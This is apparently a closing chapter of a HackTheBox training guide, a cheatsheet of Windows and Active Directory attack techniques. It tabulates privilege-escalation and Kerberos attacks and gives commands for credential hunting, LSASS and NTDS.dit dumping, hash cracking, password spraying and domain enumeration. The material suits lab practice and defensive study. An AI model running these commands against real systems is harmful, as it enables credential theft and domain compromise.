[◀ Prev: AMSI Bypass & Defender Evasion](16-amsi-defender-evasion.md) · [🏠 Index](README.md)

---

# 17 · Master Cheatsheet — All Levels

## 17.1 Windows Attack Decision Tree

| You Find... | Immediate Action | Follow-up If Stuck |
| --- | --- | --- |
| Port 445 (SMB) | Null session enum, crackmapexec, enum4linux-ng, RID cycling | smbmap -r all shares; kerbrute user enum; check GPP passwords |
| Port 88 (Kerberos) | DC present — AS-REP roast users.txt, Kerberoast with creds | kerbrute userenum; bloodhound-python DCOnly |
| Port 5985 (WinRM) | Test all creds/hashes: evil-winrm, crackmapexec winrm | PTH; check all discovered users with this port |
| Port 3389 (RDP) | Try creds/hashes; xfreerdp /u:user /p:pass /v:TARGET | PTH via /restricted-admin mode; spray carefully |
| Port 1433 (MSSQL) | Try sa:empty, default creds, Windows auth with found creds | xp_cmdshell if SA; linked server enum; UNC path for hash capture |
| SMB share readable | Recurse and download everything; grep for passwords | Check web configs, scripts, documents, GPO files |
| Valid domain creds | bloodhound-python All; check ACLs on owned user in BloodHound | LDAP description field; Kerberoast; AS-REP; enumerate shares |
| NTLM hash found | PTH to SMB/WinRM/RDP; crackmapexec spray subnet | PTH with impacket-psexec/wmiexec; spray all users |
| SeImpersonate priv | JuicyPotatoNG / PrintSpoofer / GodPotato -> SYSTEM | Try different potato if one fails; check OS version for best tool |
| SeBackupPrivilege | diskshadow + robocopy NTDS.dit; reg save SAM+SYSTEM | BackupOperatorToDA tool; manual VSS method |
| BloodHound path | Follow edge types: GenericAll/Write/ForceChangePassword/DCSync | Check each node's outbound edges; test ACL tools one by one |
| AD CS present | certipy find -vulnerable; check ESC1-8 misconfigs | ESC1 most common; ESC8 via NTLM relay; check CA ACLs |
| Credentials in file | Try on all protocols, all users; check for reuse pattern | Spray with season/year variations: Winter2024!, Company1! |

## 17.2 Windows Privilege Escalation Quick Reference

| Vector | Check Command | Exploit Path |
| --- | --- | --- |
| SeImpersonatePrivilege | whoami /priv | JuicyPotatoNG / PrintSpoofer / GodPotato -> SYSTEM |
| SeBackupPrivilege | whoami /priv | diskshadow + robocopy NTDS.dit; reg save SAM/SYSTEM |
| SeDebugPrivilege | whoami /priv | Dump LSASS memory -> extract credentials |
| Unquoted service | wmic service get pathname \| findstr /iv C:\Windows | Place malicious exe at unquoted space; restart service |
| Weak service perms | accesschk.exe -uwcqv * /accepteula | sc config svc binpath= shell.exe; sc stop/start |
| AlwaysInstallElevated | reg query HKLM+HKCU ...Installer /v AII (both=1) | msfvenom .msi; msiexec /quiet /qn /i shell.msi |
| Scheduled task writable | schtasks /query /fo LIST /v; icacls task_script | Append reverse shell to script or overwrite binary |
| DLL hijacking | Find-ProcessDLLHijack; Procmon NAME NOT FOUND | Place malicious DLL in app directory before System32 |
| DPAPI credentials | cmdkey /list; Seatbelt CredEnum | Seatbelt/Mimikatz DPAPI decrypt; domain backup key |
| AutoLogon registry | reg query HKLM ...Winlogon DefaultPassword | Read cleartext password; reuse across all services |
| GPP password | findstr /S cpassword \\domain\SYSVOL\ | gpp-decrypt cpassword_value -> cleartext |
| ACL GenericAll | BloodHound outbound edges; Find-InterestingAcl | Reset password; add to group; targeted Kerberoast |
| ACL WriteDACL | BloodHound -> Check on domain object | Add DCSync rights to owned user -> secretsdump |
| AD CS ESC1 | certipy find -vulnerable | Request cert as DA; certipy auth -> NT hash - > PTH |

## 17.3 Kerberos Attacks Quick Reference

| Attack | Requires | Tool | Crack Mode |
| --- | --- | --- | --- |
| Kerberoasting | Valid domain user credentials | GetUserSPNs.py / Rubeus kerberoast | hashcat -m 13100 |
| AS-REP Roasting | Username list (no creds needed) | GetNPUsers.py / Rubeus asreproast | hashcat -m 18200 |
| Pass-the-Ticket | Valid .kirbi or .ccache ticket file | Rubeus ptt / impacket -k -no-pass | N/A — use ticket directly |
| Overpass-the-Hash | NTLM hash of domain user | Rubeus asktgt /rc4: / mimikatz pth | N/A — exchange hash for TGT |
| Golden Ticket | krbtgt NTLM hash + Domain SID | mimikatz kerberos::golden / ticketer | N/A — forge TGT |
| Silver Ticket | Machine account NTLM hash + Domain SID | mimikatz kerberos::golden /service | N/A — forge TGS |
| Unconstrained Deleg. | Control of host with flag set | Rubeus monitor + SpoolSample/Petitpotam | N/A |
| Constrained Deleg. | Control of account with msDS-AllowedTo | Rubeus s4u / getST.py         N/A |  |
| RBCD | GenericWrite on computer account | addcomputer.py + getST.py     N/A |  |
| Shadow Credentials | GenericWrite on target account | certipy shadow / Whisker +    N/A Rubeus |  |

## 17.4 Credential Hunting Quick Reference

```bash
# Windows credential locations — check ALL on every machine:

# 1. Registry
reg query HKLM /f password /t REG_SZ /s
reg query 'HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon'
reg query 'HKCU\SOFTWARE\SimonTatham\PuTTY\Sessions' /s

# 2. Common files
type C:\inetpub\wwwroot\web.config 2>nul
findstr /si password C:\inetpub\*.config C:\inetpub\*.xml 2>nul
dir /s /b C:\Users\*password* C:\Users\*cred* 2>nul

# 3. PowerShell history
type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt

# 4. Credential Manager
cmdkey /list

# 5. Unattend.xml (deployment credentials)
dir /s /b C:\unattend.xml C:\sysprep.xml C:\*unattend*.xml 2>nul

# 6. SYSVOL GPP passwords
findstr /S /I cpassword \\domain.local\SYSVOL\domain.local\Policies\*.xml
gpp-decrypt 'cpassword_base64_value'

# 7. NTDS.dit (if DC and have SeBackupPrivilege)
diskshadow + robocopy -> impacket-secretsdump LOCAL
```

## 17.5 Essential Command Reference

```bash
# ── KALI ATTACKER COMMANDS ───────────────────────────────────────────
# Set up HTTP server
python3 -m http.server 8000
impacket-smbserver share . -smb2support

# Quick hash crack (NTLM)
hashcat -m 1000 hashes.txt /usr/share/wordlists/rockyou.txt --force

# AS-REP Roast + crack
impacket-GetNPUsers domain.local/ -usersfile users.txt -no-pass -dc-ip $TARGET
hashcat -m 18200 asrep.hash rockyou.txt

# Kerberoast + crack
impacket-GetUserSPNs domain.local/user:pass -dc-ip $TARGET -request
hashcat -m 13100 spn.hash rockyou.txt

# ── WINDOWS TARGET COMMANDS (after shell) ───────────────────────────
whoami /all && ipconfig /all && systeminfo | findstr /i 'OS Name\|Domain'
net user && net localgroup administrators
netstat -ano
.\winPEASx64.exe 2>$null
.\JuicyPotatoNG.exe -t * -p cmd.exe -a '/c whoami > C:\Temp\out.txt' && type
C:\Temp\out.txt

# ── EVIL-WINRM UPLOADS ────────────────────────────────────────────────
# Upload file:
upload /local/path/tool.exe C:\Temp\tool.exe
# Download file:
download C:\Users\user\Desktop\user.txt /local/path/
```

## 17.6 AD Enumeration Commands Cheatsheet

```bash
# From Kali — anonymous / guest
crackmapexec smb $TARGET --shares -u '' -p ''
enum4linux-ng -A $TARGET
impacket-lookupsid anonymous@$TARGET -no-pass
impacket-GetNPUsers domain.local/ -usersfile users.txt -no-pass -dc-ip $TARGET

# From Kali — with valid creds
bloodhound-python -u user -p pass -d domain.local -ns $TARGET -c All
impacket-GetUserSPNs domain.local/user:pass -dc-ip $TARGET -request
ldapdomaindump -u 'domain.local\user' -p pass $TARGET
certipy find -username user@domain.local -password pass -dc-ip $TARGET -vulnerable

# From Windows — PowerView
Import-Module .\PowerView.ps1
Get-DomainUser * -Properties description | Where-Object {$_.description}
Get-DomainUser -SPN | select cn,serviceprincipalname
Find-InterestingDomainAcl
Find-LocalAdminAccess
Get-DomainGroupMember 'Domain Admins'
```

### Final Tips For Windows HTB Success

- 1. Always add hostname AND domain to /etc/hosts before attempting Kerberos auth. 
- 2. When you get any creds, try them on EVERY protocol: SMB, WinRM, RDP, LDAP, MSSQL. 
- 3. Run BloodHound as soon as you have valid domain credentials — it shows you the path. 
- 4. Check whoami /priv immediately after every shell — SeImpersonatePrivilege is your fastest route to SYSTEM. 
- 5. Password spraying with Season+Year patterns (Winter2024!, Spring2025!) is highly effective on real-world HTB machines. 
- 6. Look for passwords in user AD descriptions — a shocking number of HTB machines store creds there. 
- 7. AMSI bypass FIRST before running any PowerShell tool. 
- 8. AD CS is present and misconfigured on a large percentage of Hard/Insane machines — always run certipy find.

— END OF GUIDE — Happy Hacking on HackTheBox Windows! 🪟⚔

---

[◀ Prev: AMSI Bypass & Defender Evasion](16-amsi-defender-evasion.md) · [🏠 Index](README.md)
